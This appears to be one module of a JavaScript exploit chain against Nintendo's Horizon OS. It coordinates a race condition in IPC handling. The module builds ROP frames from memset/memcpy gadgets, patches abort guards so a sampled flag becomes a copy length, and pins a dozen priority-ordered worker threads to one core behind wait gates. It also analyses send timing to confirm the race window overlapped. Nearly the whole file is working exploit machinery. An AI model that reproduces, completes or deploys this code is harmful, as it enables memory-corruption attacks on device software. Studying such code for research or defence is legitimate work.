/*
 * Wave orchestration for the reserved-gap race.
 *
 * Covers CMIF context wrapping, the synchronization gate layout, the worker step
 * helpers, frame argument addressing, frame backup and restore, wave execution,
 * and the timing and overlap analysis.
 *
 * Reads globals from config.mjs, memory.js, transport.js, decode.js, rop.js,
 * threads.js and format.js.
 */

/*
 * ----- CMIF context wrapping -----
 * Stamp a prepared IPC packet with a CMIF context token, which turns HIPC type 4
 * (Request) into type 6 (RequestWithContext).
 */
function applyCmifContext(pkt, ctx) {
    var first = Number(read32(pkt)) >>> 0;
    var second = Number(read32(pkt + 4n)) >>> 0;
    var at = 8;

    if (second >>> 31) {
        var special = Number(read32(pkt + 8n)) >>> 0;
        at += 4 + ((special & 1) ? 8 : 0);
        at += 4 * (((special >>> 1) & 15) + ((special >>> 5) & 15));
    }

    at += ((first >>> 16) & 15) * 8;
    at += (((first >>> 20) & 15) + ((first >>> 24) & 15) +
        ((first >>> 28) & 15)) * 12;
    at = (at + 15) & ~15;
    write32(pkt, BigInt(((first & 0xFFFF0000) | 6) >>> 0));
    write32(pkt + BigInt(at + 4), 1n);
    write32(pkt + BigInt(at + 12), BigInt(ctx));
}

/*
 * ----- Synchronization gate block -----
 * Allocate the gate block every wave worker waits on, and name each gate and flag
 * inside it.
 *
 * Returns an object holding the address of each one.
 */
function createGateBlock() {
    var block = allocPage(0x10000);
    call_rop(GADGET_MEMSET, block, 0n, BigInt(0x10000));
    return {
        block: block,
        masterGate:         block,
        bottleneckDoneGate: block + 0x100n,
        groupReleasedGate:  block + 0x200n,
        guardLaunchedGate:  block + 0x300n,
        bottleneckFinished: block + 0x400n,
        completedFlag:      block + 0x500n,
        earlyHole:          block + 0x600n,
        sampledCompleted:   block + 0x700n,
        sampledEarlyHole:   block + 0x800n,
        zeroByte:              block + 0x900n,
        spacingDecision:       block + 0xA00n,
        roleDoneFlags:         block + 0xB00n,
        /*
         * One word per held role (canary plus the dose slots), at `heldReadyGate + 4 * i`.
         * A held role raises its word immediately before its send; the trigger waits for all
         * of them and then sleeps 100 us, so every held span starts before the first copy and
         * is still in flight when it leaves. The block is memset by the wave reset.
         */
        heldReadyGate:         block + 0xE00n,
        /*
         * Persistent field-copy pool: two alternating start gates so a stale
         * completion cannot release the next wave, one completion word per worker
         * role, the stop flag the worker checks after every wake, and the flag
         * that turns the trigger's compound extra sends on.
         */
        alternateMasterGate:       block + 0x1500n,
        poolCompletionGates: [block + 0x1600n, block + 0x1700n, block + 0x1800n,
            block + 0x1900n, block + 0x1A00n],
        poolStopFlag:              block + 0x1B00n,
        compoundRunFlag:           block + 0x1C00n,
        /*
         * The main copy wave runs the active roles on the VM pool, so it needs one
         * completion gate per worker. These live above the pool slots and are cleared
         * by the same gate-block memset as every other wave gate.
         */
        vmPoolCompletionGates: [block + 0x3000n, block + 0x3100n, block + 0x3200n,
            block + 0x3300n, block + 0x3400n, block + 0x3500n, block + 0x3600n,
            block + 0x3700n, block + 0x3800n, block + 0x3900n, block + 0x3A00n,
            block + 0x3B00n, block + 0x3C00n],
        vmPoolStopFlag:            block + 0x3D00n,
        compoundFlag:              block + 0x2080n
    };
}

/*
 * ----- Worker step helpers -----
 * Each helper returns a call descriptor for buildRawFrame.
 */

/*
 * Worker deadlines, shared by both executors.
 *
 * Healthy waves finish in tens of milliseconds, and the W9 probes measured up to ~18 ms on
 * the loaded heap, so the release and bottleneck gates keep a 100 ms budget. Guard readiness
 * gates come after that release: a guard only sleeps <=250 us before its tick and ready word,
 * so 20 ms bounds a missing guard without slowing the wave. The gate wait stays shorter than
 * the host deadline so a VM worker can take its timeout branch before the host gives up.
 */
var WORKER_WAIT_TIMEOUT_NS = 100000000n;   // 100 ms default gate wait
var WAVE_POLL_TIMEOUT_US = 1200000;        // 1.2 s host poll for all worker sends
var WAVE_JOIN_TIMEOUT_MS = 400;            // 400 ms shared by every worker join

function WAIT(addr, timeoutNs) {
    var timeout = timeoutNs === undefined ? WORKER_WAIT_TIMEOUT_NS : timeoutNs;
    return { fn: F_WaitForAddress,  args: [addr, 0n, 1n, timeout] };
}
function SIGNAL(addr)     {
    return { fn: F_SignalToAddress,  args: [addr, 1n, 0n, 0x7FFFFFFFn] };
}
function SLEEP(ns)        {
    return { fn: F_Sleep,            args: [BigInt(ns), 0n, 0n, 0n] };
}
function TICK()           {
    return { fn: F_Tick,             args: [0n, 0n, 0n, 0n] };
}
function SEND(pkt, handle){
    return { fn: IPC_SEND_DISPATCHER,args: [BigInt(handle), pkt, 0x1000n, 0n] };
}
function SETB(dst, val)   {
    return { fn: GADGET_MEMSET,      args: [dst, BigInt(val), 1n, 0n] };
}
function MCPY(dst, src, len){
    return { fn: GADGET_MEMCPY,    args: [dst, src, BigInt(len), 0n] };
}

/*
 * ----- Frame argument slot -----
 * Compute where one argument of one step sits inside a ROP frame. Patching a frame
 * between waves goes through here, for instance to swap a handle.
 */
function frameArgSlot(frameAddr, count, stepIndex, argIndex) {
    var tables = 0x1000;
    var s = (Math.ceil((tables + count * 0x100) / 0x1000) * 0x1000) + 0x10000;
    var FSTEP = 0x140;

    if (argIndex === 0) {
        if (stepIndex === 0) {
            return frameAddr + 0x30n;
        }

        return frameAddr + BigInt(s + (stepIndex - 1) * FSTEP + 0xe8);
    }

    var sp = s + stepIndex * FSTEP;

    if (argIndex === 1) {
        return frameAddr + BigInt(sp + 0x10);
    }

    if (argIndex === 2) {
        return frameAddr + BigInt(sp + 0x20);
    }

    return frameAddr + BigInt(sp + 0x28);
}

// ----- Frame backup and restore -----

/**
 * Build the worker frames, patch the trigger abort guards, and keep a pristine copy
 * of every frame and packet.
 *
 * `sendIndices` holds the last SEND step of each of the 13 worker roles.
 *
 * `sharedPktBackups` reuses the packet backups of another frame set. A second plan
 * that only changes one role's steps sends the same packets, so rebuilding their
 * backups would allocate thirteen pages to hold the same bytes twice.
 *
 * @returns {{frames: object[], backups: bigint[], pktBackups: bigint[]}}
 */
function buildWaveFrames(plans, packets, triggerBuf, sendIndices, sharedPktBackups) {
    var frames = new Array(13);

    for (var role = 0; role < 13; role++) {
        if (plans[role]) {
            frames[role] = buildRawFrame(plans[role]);
        }
    }

    // Trigger frame (role 12): wire abort-guard copy-to-length patches.
    /* Every abort guard is a pair: MCPY(0n, flag, 4) then
     * MCPY(triggerBuf, zeroByte, 0). The first MCPY's destination (0n) gets patched
     * to point at the second MCPY's length slot, so the sampled flag value becomes
     * the copy length at runtime. A MCPY with dst === 0n marks one of these guards.
     */
    var tf = frames[12].frame;
    var tc = frames[12].count;
    var triggerPlan = plans[12];
    for (var j = 0; j < triggerPlan.length - 1; j++) {
        if (triggerPlan[j].fn === GADGET_MEMCPY &&
            triggerPlan[j].args[0] === 0n) {
            write64(frameArgSlot(tf, tc, j, 0),
                    frameArgSlot(tf, tc, j + 1, 2));
        }
    }

    var frameBackups = [];
    for (var i = 0; i < 13; i++) {
        if (!frames[i]) {
            continue;
        }

        var bk = allocPage(frames[i].size);
        call_rop(GADGET_MEMCPY, bk, frames[i].frame, BigInt(frames[i].size));
        frameBackups[i] = bk;
    }

    var pktBackups = sharedPktBackups || [];

    if (!sharedPktBackups) {
        for (var i = 0; i < 13; i++) {
            if (!packets[i]) {
                continue;
            }

            pktBackups[i] = allocPage(0x2000);
            call_rop(GADGET_MEMCPY, pktBackups[i], packets[i], 0x1000n);
        }
    }

    return { frames: frames, backups: frameBackups, pktBackups: pktBackups };
}

// Allocate the per-worker buffers that get reused: stack, handleBuf, waitBuf.
function allocWorkerResources(roles) {
    var resources = [];

    for (var index = 0; index < roles.length; index++) {
        var role = roles[index];
        resources[role] = {
            stack: allocPage(RAW_THREAD_STACK_SIZE),
            handleBuf: allocPage(0x10),
            waitBuf: allocPage(0x20)
        };
    }

    return resources;
}

/*
 * Put the wave state back where the last wave found it: gates, packets, frames and
 * the trigger buffer.
 *
 * extraBackups is { packets: [{pkt, backup}], triggerBuf, triggerFirstByte }.
 */
function resetWaveState(frames, backups, packets, pktBackups, gates, extra) {
    call_rop(GADGET_MEMSET, gates.block, 0n, BigInt(0x10000));

    for (var k = 0; k < frames.length; k++) {
        if (!frames[k]) {
            continue;
        }

        call_rop(GADGET_MEMCPY, packets[k], pktBackups[k], 0x1000n);
    }

    if (extra && extra.packets) {
        for (var k = 0; k < extra.packets.length; k++) {
            call_rop(GADGET_MEMCPY, extra.packets[k].pkt, extra.packets[k].backup, 0x1000n);
        }
    }

    if (extra && extra.triggerBuf) {
        write8(extra.triggerBuf, BigInt(extra.triggerFirstByte || 0x2F));
    }

    for (var k = 0; k < frames.length; k++) {
        if (!frames[k]) {
            continue;
        }

        call_rop(GADGET_MEMCPY, frames[k].frame, backups[k], BigInt(frames[k].size));
    }
}

// ----- Wave execution -----

/*
 * Run one wave: create every worker, start them, signal the gate, poll, then join.
 *
 * workerRoles lists the active slot indices, for example
 * [0,1,2,3,4,5,6,9,10,11,12]. Priorities are assigned contiguously in that order;
 * Horizon runs the highest-priority runnable worker first on the pinned core.
 *
 * Returns { created, pinned, started, done, joined, workerStateSafe, workers }.
 */
function executeWave(frames, scheduling, resources, gates, sendIndices,
                     workerRoles) {

    var pinCore = scheduling.core;
    var workerCount = workerRoles.length;

    var workers = new Array(13);
    var createFailed = false;
    for (var wi = 0; wi < workerCount; wi++) {
        var role = workerRoles[wi];
        workers[role] = createRawWorker(frames[role].frame,
                                        { priority: scheduling.priority + wi, core: pinCore },
                                        resources[role]);

        if (workers[role].rc !== 0) {
            createFailed = true;
            break;
        }
    }

    var created = 0;
    for (var wi = 0; wi < workerCount; wi++) {
        if (workers[workerRoles[wi]] &&
            workers[workerRoles[wi]].rc === 0) {
            created++;
        }
    }

    if (created < workerCount) {
        for (var wi = 0; wi < workerCount; wi++) {
            var w = workers[workerRoles[wi]];

            if (w && w.rc === 0 && w.handle) {
                closeRawThread(w.handle);
            }
        }

        return {
            created: created, pinned: 0, started: 0, done: 0, joined: 0,
            workerStateSafe: true, workers: workers };
    }

    // Set a single-core affinity mask before any worker can run.
    var pinned = 0;
    for (var wi = 0; wi < workerCount; wi++) {
        var roleForPin = workerRoles[wi];
        var pinRc = pinWorkerToCore(workers[roleForPin].handle, pinCore);

        if (pinRc === 0) {
            pinned++;
        }
    }

    if (pinned < workerCount) {
        for (var wi = 0; wi < workerCount; wi++) {
            closeRawThread(workers[workerRoles[wi]].handle);
        }

        return {
            created: created, pinned: pinned,
            started: 0, done: 0, joined: 0,
            workerStateSafe: true, workers: workers
        };
    }

    var started = 0;
    for (var wi = 0; wi < workerCount; wi++) {
        if (startRawWorker(workers[workerRoles[wi]]) === 0) {
            started++;
        }
    }

    if (started < workerCount) {
        write8(gates.block, 0n);
        call_rop(F_SignalToAddress, gates.masterGate, 1n, 0n, 0x7FFFFFFFn);
        var safe = true;
        var startJoinDeadline = Date.now() + WAVE_JOIN_TIMEOUT_MS;
        for (var wi = 0; wi < workerCount; wi++) {
            var role = workerRoles[wi];

            if (!workers[role].handle) {
                continue;
            }

            if (!workers[role].started) {
                closeRawThread(workers[role].handle);
                continue;
            }

            var remainingMs = startJoinDeadline - Date.now();

            if (remainingMs <= 0) {
                safe = false;
                continue;
            }

            var rc = waitRawThread(workers[role].handle,
                                   BigInt(Math.ceil(remainingMs)) * 1000000n,
                                   resources[role].waitBuf);

            if (rc === 0) {
                closeRawThread(workers[role].handle);
            } else {
                safe = false;
            }
        }

        return { created: created, pinned: pinned, started: started,
            done: 0, joined: 0,
            workerStateSafe: safe, workers: workers };
    }

    /*
     * Give the workers time to settle on their gates. On a single core with
     * priority order they reach WAIT(masterGate) within microseconds, so 2ms is
     * plenty.
     */
    call_rop(F_Sleep, 2000000n);

    var signalResult = call_rop(F_SignalToAddress,
                                gates.masterGate, 1n, 0n, 0x7FFFFFFFn);
    var waveT0 = call_rop(F_Tick);

    /*
     * Poll until every active worker has finished its last SEND, giving up after the shared
     * 1.2 s budget. The bound is expressed in microseconds, not in raw ticks, so a different
     * counter rate cannot stretch it.
     */
    var done = 0;
    for (var iter = 0; iter < 30000; iter++) {
        done = 0;
        for (var wi = 0; wi < workerCount; wi++) {
            var role = workerRoles[wi];

            if (sendIndices[role] < 0 ||
                readFrameResult(frames[role].frame,
                                sendIndices[role]) !== FRAME_SENTINEL) {
                done++;
            }
        }

        if (done === workerCount) {
            break;
        }

        if (ticksToUs(call_rop(F_Tick) - waveT0) > WAVE_POLL_TIMEOUT_US) {
            break;
        }

        call_rop(F_Sleep, 200000n);
    }

    var joined = 0;
    var safe = true;
    var joinDeadline = Date.now() + WAVE_JOIN_TIMEOUT_MS;
    for (var wi = 0; wi < workerCount; wi++) {
        var role = workerRoles[wi];
        var remainingMs = joinDeadline - Date.now();

        if (remainingMs <= 0) {
            safe = false;
            continue;
        }

        var rc = waitRawThread(workers[role].handle,
                               BigInt(Math.ceil(remainingMs)) * 1000000n,
                               resources[role].waitBuf);

        if (rc === 0) {
            closeRawThread(workers[role].handle);
            joined++;
        } else {
            safe = false;
        }
    }

    return {
        created: created, pinned: pinned, started: started,
        done: done, joined: joined,
        workerStateSafe: safe, workers: workers, waveT0: waveT0,
        signalResult: signalResult
    };
}

// ----- Timing and overlap analysis -----

/*
 * Collect the send-interval spans from the frame results: one { name, start, end }
 * per role whose SEND completed.
 */
function collectSpans(frames, sendIndices, roleLabels, firstSendIndices) {
    var spans = [];
    for (var i = 0; i < sendIndices.length; i++) {
        /* An empty role slot carries no send index: reject -1 and the undefined hole a
         * sparse index list can leave. */
        if (!(sendIndices[i] >= 0)) {
            continue;
        }

        /*
         * A role with several sends spans from the tick before its first send to the tick after
         * its last one; reading both ends off the last send covered only the final copy.
         */
        var startIndex = Array.isArray(firstSendIndices) && firstSendIndices[i] >= 0
            ? firstSendIndices[i] : sendIndices[i];
        var pre = readFrameResult(frames[i].frame, startIndex - 1);
        var post = readFrameResult(frames[i].frame, sendIndices[i] + 1);

        if (pre === FRAME_SENTINEL || post === FRAME_SENTINEL) {
            continue;
        }

        spans.push({ name: roleLabels[i], start: pre, end: post });
    }
    return spans;
}

function getSpan(spans, name) {
    for (var i = 0; i < spans.length; i++) {
        if (spans[i].name === name) {
            return spans[i];
        }
    }
    return null;
}

/*
 * Qualify the overlap window: check which overlapRoles sit where they should
 * relative to the trigger span.
 *
 * throughRoles must start before trigger.start and end after trigger.end.
 * heldRoles must start before trigger.start and end after trigger.start.
 *
 * Returns { shapeCount, shapeMissing[], pendingDuring[], receiveMarginUs }.
 */
function qualifyOverlap(spans, trigSpan, overlapRoles, throughRoles, heldRoles) {
    if (!trigSpan) {
        return {shapeCount: 0, shapeMissing: [], pendingDuring: [],
            receiveMarginUs: null};
    }

    var pendingDuring = [];
    for (var i = 0; i < spans.length; i++) {
        var s = spans[i];

        if (s.name !== "trigger" && s.start <= trigSpan.start && s.end >= trigSpan.end) {
            pendingDuring.push(s.name);
        }
    }

    var shapeMissing = overlapRoles.filter(function(name) {
        var span = getSpan(spans, name);

        if (!span || !(span.start < trigSpan.start)) {
            return true;
        }

        return throughRoles.indexOf(name) >= 0
            ? !(trigSpan.end < span.end)
            : !(trigSpan.start < span.end);
    });

    var holeSpan = getSpan(spans, "bottleneck");
    /*
     * The tightest dose slot, not a hardcoded label: the margin must pass at the weakest link,
     * and which slot starts last follows the guard delays, not the role naming.
     */
    var tightestGuard = null;

    for (var gi = 0; gi < spans.length; gi++) {
        var candidate = spans[gi];

        if (candidate.name.indexOf("guard") !== 0 && candidate.name.indexOf("filler") !== 0) {
            continue;
        }

        if (!tightestGuard || candidate.start > tightestGuard.start) {
            tightestGuard = candidate;
        }
    }

    var marginUsRaw = (holeSpan && tightestGuard)
        ? ticksToUs(holeSpan.end - tightestGuard.start) : null;
    var receiveMarginUs = marginUsRaw;

    /*
     * A margin of minutes is not a margin: it means one of the two ends came from a slot the
     * frame no longer stamps, so the subtraction is meaningless. Report it unmeasured instead of
     * letting a fake number decide a gate.
     */
    if (receiveMarginUs !== null && Math.abs(receiveMarginUs) > 1000000) {
        receiveMarginUs = null;
    }

    return {
        shapeCount: overlapRoles.length - shapeMissing.length,
        shapeMissing: shapeMissing,
        pendingDuring: pendingDuring,
        receiveMarginUs: receiveMarginUs,
        marginUsRaw: marginUsRaw,
        marginSpan: tightestGuard ? tightestGuard.name : null
    };
}

// Index of the last SEND step in a plan.
function findLastSendIndex(plan) {
    var last = -1;
    for (var k = 0; k < plan.length; k++) {
        if (plan[k].fn === IPC_SEND_DISPATCHER) {
            last = k;
        }
    }
    return last;
}

// Index of the SEND step that carries a given packet.
function findSendForPacket(plan, packet) {
    for (var k = 0; k < plan.length; k++) {
        if (plan[k].fn === IPC_SEND_DISPATCHER && plan[k].args[1] === packet) {
            return k;
        }
    }
    return -1;
}

// Read a role's send transport code: 0 means success, anything else is the error.
function roleSendCode(frames, role, sendIndex) {
    if (!(sendIndex >= 0)) {
        return null;
    }

    var value = readFrameResult(frames[role].frame, sendIndex);
    return value === FRAME_SENTINEL ? null : (Number(value) >>> 0);
}
